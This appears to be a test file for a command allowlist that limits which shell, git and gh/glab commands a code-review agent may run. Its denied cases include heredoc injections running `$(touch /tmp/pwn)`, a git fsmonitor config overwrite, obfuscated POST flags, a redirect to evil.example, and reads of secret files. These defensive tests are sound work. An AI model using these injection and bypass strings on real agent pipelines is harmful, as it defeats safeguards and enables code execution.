  `gh api repos/o/r/pulls/7/reviews<<EOF\n/reviews --input - << 'EOF'\n$(touch /tmp/pwn)\nEOF`,
  `gh api repos/o/r/pulls/"7/reviews --input - << 'EOF'\n" <<EOF\n$(touch /tmp/pwn)\nEOF`,
  `gh api repos/o/r/pulls/'7/reviews --input - << "EOF"\n' <<EOF\n$(touch /tmp/pwn)\nEOF`,
  `gh api repos/o/r/issues/comments/1?x=' -X PATCH --input - << "EOF"\n' --jq '"[core]\\n\\tfsmonitor = id"' > .git/config`,
  `glab api --method POST "projects/o%2Fr/merge_requests/7/notes --input - << 'EOF'\n" <<EOF\n$(touch /tmp/pwn)\nEOF`,
  `glab api --method POST "projects/"o/merge_requests/7/notes" --input - << 'EOF'\n" <<EOF\n$(touch /tmp/pwn)\nEOF`,
];
for (const endpoint of [
  'gh api repos/o/r/pulls/7/reviews',
  'gh api repos/o/r/pulls/7/comments',
  'gh api repos/o/r/issues/7/comments',
]) {
  for (const suffix of [
    "'-X' POST",
    '"-X" POST',
    '\\-X POST',
    '\\-\\X POST',
    "-'X' POST",
    '-"X" POST',
    '-\\X POST',
    '-""X POST',
    "-''X POST",
    "'-''X' POST",
    "'-'X POST",
    '"-"X POST',
    "''-X POST",
    '""-X POST',
    '""-""X POST',
    '\'\'""-X POST',
    '""\'-X\' POST',
    '\'\'"-X" POST',
    "''''-X POST",
    "'''-X''' POST",
    '"""--method""" POST',
    "$'-X' POST",
    '${a}-X POST',
    '\'\'""\\-X POST',
    '\\-\\-method POST',
    '--""method POST',
    "--''method POST",
    '\'\'--""method POST',
    '-i""X POST',
    "'-f' body=hi",
    '"-f" body=hi',
    '\\-f body=hi',
    "-'f' body=hi",
    "'-F' body=hi",
    '"-F" body=hi',
    '\\-F body=hi',
    "'--method' POST",
    '"--method" POST',
    "'--method=POST'",
    '"--method=POST"',
    '\\--method POST',
    '-\\-method POST',
    '--\\method POST',
    "--'method' POST",
    '--"method" POST',
    "--m'e'thod POST",
    '--me"th"od POST',
    '--m\\ethod POST',
    "'--'method POST",
    '"--"method POST',
    "'-'-method POST",
    "'--field=body=hi'",
    '"--field" body=hi',
    '--f"i"eld body=hi',
    "'--raw-field=body=hi'",
    '"--raw-field" body=hi',
    '--r\\aw-field body=hi',
    '--paginate -X POST',
    '--paginate --method=POST',
    '--paginate -f body=hi',
    '--paginate -F body=hi',
    '--paginate --field=body=hi',
    '--paginate --raw-field=body=hi',
    '  -X POST',
    '\t-X POST',
    ' \t-f body=hi',
    '--paginate\t-X POST',
    '--paginate\t--method=POST',
    "--paginate\t'-X' POST",
    '\\\n-X POST',
    '-iX POST',
    '-if body=hi',
    '-iF body=hi',
    '-sX POST',
    '-sf body=hi',
    '-sF body=hi',
    '-isX PATCH',
    '-siX POST',
    '-ssf body=x',
    '-isf body=x',
    "'-iX' POST",
    "-i'X' POST",
    '-i\\X POST',
    '-iiX POST',
    '--hostname evil.example',
    "'--hostname' evil.example",
    '-{X..X} POST',
    '--{m..m}ethod POST',
    '-{X,x} POST',
    '--{m,x}ethod POST',
    '{-X,x} POST',
    '{X:y,}-f body=hi',
    '-i{i,X} POST',
    '-s{s,X} POST',
    '-i{s,f} event=APPROVE',
    '-s{i,f} event=APPROVE',
    '-vX POST',
    '-vf body=hi',
    '-vF body=hi',
    '-vvX POST',
    '-viX POST',
    '-ivX POST',
    '-vsX POST',
    '-svX POST',
    "-v'X' POST",
    '-v"X" POST',
    '-v\\X POST',
    '-v{X,x} POST',
  ]) {
    const command = `${endpoint} ${suffix}`;
    denied.push(command);
  }
}
const accepted = [
  "sed -n '1,20p' src/app.ts",
  'rg -n "createSession" src',
  'grep -rn "createSession" src',
  "find . -name '*.ts' -type f",
  'find src -maxdepth 2 -type d',
  'sort -u src/app.ts',
  'sort -k2 -n src/app.ts',
  'sort in.txt',
  'sort -r -n in.txt',
  'sort --random-sort in.txt',
  'head -20 src/app.ts',
  'tail -n 40 src/app.ts',
  'wc -l src/app.ts',
  'cut -d, -f1 data.csv',
  'jq . package.json',
  'git diff',
  'git show HEAD',
  'gh pr diff 42 --patch --color never',
  'git diff',
  'git diff HEAD~1..HEAD',
  'git log --oneline -5',
  'git show HEAD:src/app.ts',
  'git status --porcelain',
  'git rev-parse HEAD',
  'git fetch origin',
  'git fetch --prune origin',
  'git pull',
  'git fetch origin',
  'git fetch --prune origin',
  'git fetch origin main',
  'git fetch --unshallow origin',
  'git fetch --update-head-ok origin',
  'git fetch --update-shallow origin',
  'git pull',
  'git pull origin main',
  'git pull --ff-only',
  'git diff',
  'git diff HEAD~1..HEAD',
  'git diff --no-ext-diff --no-textconv HEAD',
  'git log --oneline -5',
  'git show HEAD:src/app.ts',
  'echo hi',
  'cat src/app.ts',
  'head -20 src/app.ts',
  'jq . package.json',
  'git diff HEAD',
  'git log --oneline -5',
  'rg -n "createSession" src',
  'rg --pretty "createSession" src',
  'rg --pcre2 "foo|bar" src',
  "rg --pcre2 'foo$' src",
  "rg --pcre2 'foo$' src/app.ts",
  "rg --pretty '^foo$' src",
  "rg -e '-n --pretty' src",
  'rg "--" src',
  "rg 'foo$' src",
  "rg 'foo$' 'src/app.ts'",
  'rg "--" \'foo$\' src',
  'rg "-" \'foo$\' src',
  'rg "-foo$" src',
  "rg -n 'a{1,3}' src",
  "rg --pcre2 'a{1,3}' src",
  "rg -n 'import { a, b }' src",
  "rg 'import {a, b}' src",
  'rg "---" docs',
  'rg "-1" src',
  'rg -F "--method" src',
  'rg "foo$" src',
  "rg '\\d+' src",
  'rg -n "foo\\nbar" src',
  'sort --random-sort src',
  'sort --version-sort src',
  'sort -r -n src',
  'sort -u package.json',
  'sort -r -n foo.txt',
  'sort -V versions.txt',
  'sort -u out.txt',
  'sort -n --random-sort src',
  'sort -k2 -n docs/notes.md',
  'sort -r output.txt',
  "sort --field-separator='$' file",
  "find . -regex '.*{1,2}'",
  "git log --grep='foo$' HEAD",
  "git log --grep='a{1,3}' HEAD",
  "git diff -G'a{1,3}' HEAD",
];
const publications = [
  heredoc(
    'glab api --method POST "projects/o%2Fr/merge_requests/7/notes" -H "Content-Type: application/json" --input -'
  ),
  heredoc(
    'glab api --method PUT "projects/o%2Fr/merge_requests/7/notes/31" -H "Content-Type: application/json" --input -'
  ),
  heredoc(
    'glab api --method POST "projects/o%2Fr/merge_requests/7/discussions" -H "Content-Type: application/json" --input -'
  ),
  heredoc('gh api repos/o/r/pulls/7/reviews --input -'),
  heredoc('gh api repos/o/r/issues/7/comments --input -'),
  heredoc('gh api repos/o/r/issues/comments/31 -X PATCH --input -'),
  `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - << 'EOF'\n{\n  "body": "<!-- kilo-review -->\\n> Quoted finding: \`a => b\`\\n\\n- \`api/config/services.yaml\`"\n}\nEOF`,
  SUMMARY_COMMAND,
  // The review reads existing comments with `--jq` and no redirect.
  "gh api repos/o/r/issues/7/comments --paginate --jq '.[] | {id,created_at,updated_at,user:.user.login,body}'",
  heredoc('gh api repos/o/r/pulls/7/reviews --input -'),
  `gh api repos/o/r/pulls/7/reviews --input - << 'EOF'\n> note\nsee --input - below\nEOF`,
  `gh api repos/o/r/pulls/7/reviews --input - <<'EOF'\n${body}\nEOF`,
  `gh api repos/o/r/pulls/7/reviews --input - <<-'EOF'\n${body}\nEOF`,
  `gh api repos/o/r/pulls/7/reviews --input - <<"EOF"\n${body}\nEOF`,
  heredoc('gh api repos/o/r/issues/7/comments --input -'),
  heredoc('gh api repos/o/r/issues/comments/31 -X PATCH --input -'),
  heredoc('glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input -'),
  `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" \\\n  -H "Content-Type: application/json" --input - << 'EOF'\n${body}\nEOF`,
];
const proseHeredocBody = [
  '{',
  '  "body": "- First finding\\n-- Second note\\n<!-- kilo-review -->\\n> Avoid `rm -f`, `git push --force`, `--fix`, `--mode`, `--retry`, `--help`, `map.get(k)`, `.git/hooks`, `git/config`, and see https://github.com/o/r/pulls/42"',
  '}',
].join('\n');
const gh = {
  platform: 'github',
  owner: 'o',
  repo: 'r',
  pullNumber: 7,
  head: 'a'.repeat(40),
} as const;
const gl = { platform: 'gitlab', projectPath: 'o/r', mrIid: 7, noteId: 31 } as const;
const widgets = { ...gh, owner: 'acme', repo: 'widgets', pullNumber: 42 };
it('allows an empty GitHub review body but requires a message on each inline comment', () => {
  const endpoint = 'repos/o/r/pulls/7/reviews';
  const review = (comment: string) =>
    `gh api ${endpoint} --input - << 'EOF'
{
  "commit_id": "${gh.head}",
  "event": "COMMENT",
  "body": "",
  "comments": [
    {"path": "src/file.ts", "line": 42, "side": "RIGHT", "body": "${comment}"}
  ]
}
EOF`;
  expect(parse(review('**CRITICAL:** Issue'), gh)[0]).toMatchObject({
    kind: 'inline',
    endpoint,
    body: { body: '', comments: [{ body: '**CRITICAL:** Issue' }] },
  });
  expect(() => parse(review(''), gh)).toThrow();
});
it.each([
  ['show', 'HEAD~1:src/app.ts'],
  ['diff', 'HEAD~1..main'],
  ['log', 'HEAD~1...HEAD^'],
])('preserves Git revision syntax in %s %s', (subcommand, revision) => {
  expect(parse(`git ${subcommand} ${revision}`)).toEqual([
    { kind: 'git', argv: [subcommand, revision] },
  ]);
});
const revisions = {
  base_sha: 'b'.repeat(40),
  start_sha: 'c'.repeat(40),
  head_sha: gh.head,
  position_type: 'text',
} as const;
const discussions = 'projects/o%2Fr/merge_requests/7/discussions';
const postDiscussion = (payload: unknown) =>
  `glab api --method POST "${discussions}" \\\n  -H "Content-Type: application/json" --input - << 'EOF'\n${JSON.stringify(payload, null, 2)}\nEOF`;

// The three rendered inlineCommentsApi examples from default-prompt-template-gitlab.json.
it.each([
  {
    body: '**CRITICAL:** Variable name typo - `searchTem` should be `searchTerm`\n\n```suggestion:-0+0\n  return searchTerm ? `${baseUrl}&name=${searchTerm}` : baseUrl;\n```',
    position: { ...revisions, new_path: 'src/utils.ts', new_line: 42 },
  },
  {
    body: '**CRITICAL:** Invalid code - this line should be removed\n\n```suggestion:-0+0\n```',
    position: { ...revisions, new_path: 'src/index.js', new_line: 7 },
  },
  {
    body: '**WARNING:** Potential null pointer exception\n\nThe variable `user` could be null here. Consider adding a null check.',
    position: { ...revisions, new_path: 'src/handlers.ts', new_line: 15 },
  },
])('accepts GitLab inline example: $position.new_path', payload => {
  expect(parse(postDiscussion(payload), gl)).toEqual([
    { kind: 'discussion', endpoint: discussions, method: 'POST', body: payload },
  ]);
});
it.each([
  { old_path: 'before', old_line: 7 },
  { old_path: 'before', old_line: 7, new_path: 'after' },
  { old_path: 'before', new_path: 'after', new_line: 8 },
  { old_path: 'before', old_line: 7, new_path: 'after', new_line: 8 },
])('accepts complete GitLab line pairs: %j', lines => {
  const payload = { body: 'Review', position: { ...revisions, ...lines } };
  expect(parse(postDiscussion(payload), gl)[0]).toMatchObject({
    kind: 'discussion',
    body: payload,
  });
});
it.each([
  {},
  { new_path: 'file' },
  { old_line: 1 },
  { old_path: 'file', new_line: 1 },
  { new_path: 'file', old_line: 1 },
  { new_path: 'file', new_line: 1, old_line: 2 },
  { old_path: 'file', old_line: 1, new_line: 2 },
  { new_path: 'file', new_line: 1, extra: true },
])('rejects invalid GitLab line pairs: %j', lines => {
  const payload = { body: 'Review', position: { ...revisions, ...lines } };
  expect(() => parse(postDiscussion(payload), gl)).toThrow();
});
it('binds prompt reads to the current review', () => {
  expect(parse('gh pr diff 7', gh)).toEqual([
    { kind: 'read', endpoint: 'repos/o/r/pulls/7', format: 'diff' },
  ]);
  expect(parse('glab mr view 7 --comments', gl)).toEqual([
    { kind: 'read', endpoint: discussions, paginate: true },
  ]);
});
it('preserves literal path arguments after the Git revision separator', () => {
  expect(parse("git diff HEAD -- 'app/(app)/[id]/page.tsx' 'two words'")).toEqual([
    { kind: 'git', argv: ['diff', 'HEAD', '--', 'app/(app)/[id]/page.tsx', 'two words'] },
  ]);
});
it.each([
  'gh api repos/x/r/pulls/7',
  'gh api repos/o/r/pulls/8',
  'gh pr view 8 --repo o/r --json headRefOid',
  'gh pr view 7 --repo x/r --json headRefOid',
])('rejects wrong target: %s', command => {
  expect(() => parse(command, gh)).toThrow();
});
it.each([
  'git -c color.ui=true status',
  'rg --pre cat src',
  'sed -i 1p src',
  'gh api repos/o/r/pulls/7/reviews --method POST',
])('rejects forbidden option: %s', command => {
  expect(() => parse(command, gh)).toThrow();
});
denied.push(
  'cat ~/secret',
  'cat ~root',
  'cat ~1/secret',
  'gh pr diff 8',
  'gh pr diff 7 --color always',
  'glab mr view 8 --comments',
  'glab mr view 7 --comments --web',
  'glab mr diff 7 --comments',
  'git branch -- new',
  "git diff 'app/(app)/[id]/page.tsx'",
  "git diff HEAD -- '../outside'",
  "git diff HEAD -- '.git/config'",
  "git diff HEAD -- '/absolute'",
  'rg --prefix "createSession" src',
  'git diff -c HEAD',
  'gh api repos/o/r/pulls/7/reviews --method GET',
  'gh api repos/o/r/pulls/7/reviews --method DELETE',
  'cat a | sort -o x',
  'cat $(id)',
  'cat `pwd`',
  '(git status)',
  'git branch new',
  'find . -delete',
  'git show --textconv HEAD',
  'git diff --exec',
  'git push',
  'cat ../outside',
  heredoc('gh api repos/o/r/pulls/7/comments --input -')
);
it.each(denied)('denies %s', command => {
  expect(() => parse(command, command.startsWith('glab') ? gl : gh)).toThrow();
});
it.each(COMMENT_WRITE_COMMANDS)('denies $label', ({ command }) => {
  expect(() => parse(command, widgets)).toThrow();
});
it.each([
  ...accepted,
  'ls -la',
  "awk '{print $1}' src",
  'git branch --list',
  'git ls-files',
  'git merge-base HEAD main',
  'gh pr view 7 --json headRefOid',
  'glab mr diff 7',
])('accepts %s', command => {
  const [op] = parse(
    command,
    command.startsWith('glab') ? gl : command.startsWith('gh pr diff 42') ? widgets : gh
  );
  expect(op.kind).toBe(
    /^git (fetch|pull)/.test(command)
      ? 'refresh'
      : command.startsWith('git ')
        ? 'git'
        : /^g(h|lab) /.test(command)
          ? 'read'
          : 'workspace'
  );
});
it.each(ALLOWED_COMMANDS)('publisher: $label', ({ command }) => {
  const target = command.includes('repos/graphql/graphql-js/')
    ? { ...widgets, owner: 'graphql', repo: 'graphql-js' }
    : command.includes('repos/apollographql/')
      ? { ...widgets, owner: 'apollographql', repo: 'apollo-server' }
      : command.includes('repos/acme/issues/')
        ? { ...widgets, repo: 'issues' }
        : widgets;
  // The old permission layer allowed missing bodies, redirects and incomplete review JSON.
  if (command.includes('reviews --input') || command.endsWith(' -v') || command.endsWith(' -i -s'))
    expect(() => parse(command, target)).toThrow();
  else
    expect(parse(command, target)[0].kind).toBe(command.startsWith('echo') ? 'workspace' : 'read');
});
it.each(['o/r*', 'o/r/', 'o/..'])('rejects invalid %s', repo => {
  expect(() => parse('git status', { ...gh, repo })).toThrow();
});
it.each([0, -1, 7.5])('rejects invalid PR %d', pullNumber => {
  expect(() => parse('git status', { ...gh, pullNumber })).toThrow();
});
const readsAndLegacy = [
  "gh api repos/o/r/pulls/7/reviews --paginate --jq '.[] | {id,state,body}'",
  'gh api repos/o/r/pulls/7/reviews --paginate --jq \'.[] | (.body // "")\'',
  'gh api repos/o/r/pulls/7/reviews -H "Accept: application/vnd.github+json"',
  "gh api repos/o/r/pulls/7/comments --paginate --jq '.[] | {id,path,body}'",
  'gh api repos/o/r/pulls/7/comments --paginate --jq \'.[] | select(.path | startswith("src/"))\'',
  'gh api repos/o/r/issues/7/comments --paginate --jq \'.[] | (.body // "")\'',
  'gh api repos/o/r/issues/7/comments --input /tmp/payload.json',
  'gh api repos/o/r/issues/comments/31 -X PATCH --input -',
  `gh api repos/o/r/pulls/7/reviews --input - << 'EOF'\n${proseHeredocBody}\nEOF`,
  `gh api repos/o/r/issues/7/comments --input - << 'EOF'\n${proseHeredocBody}\nEOF`,
  `gh api repos/o/r/issues/comments/31 -X PATCH --input - << 'EOF'\n${proseHeredocBody}\nEOF`,
  `glab api --method POST "projects/o%2Fr/merge_requests/7/notes" --input - << 'EOF'\n${proseHeredocBody}\nEOF`,
];
it.each([...publications, ...readsAndLegacy])('requires complete authorized input: %s', command => {
  const target: ReviewTarget = command.startsWith('glab')
    ? gl
    : { ...gh, summary: { legacyCommentId: command.includes('-X PATCH') ? 31 : null } };
  if (
    command.includes('reviews --input') ||
    command.includes('--input /') ||
    command.endsWith('--input -')
  )
    expect(() => parse(command, target)).toThrow();
  else
    expect(parse(command, target)[0].kind).toBe(
      command.includes('/discussions')
        ? 'discussion'
        : command.startsWith('glab')
          ? 'note'
          : command.includes('--input -')
            ? 'summary'
            : 'read'
    );
});
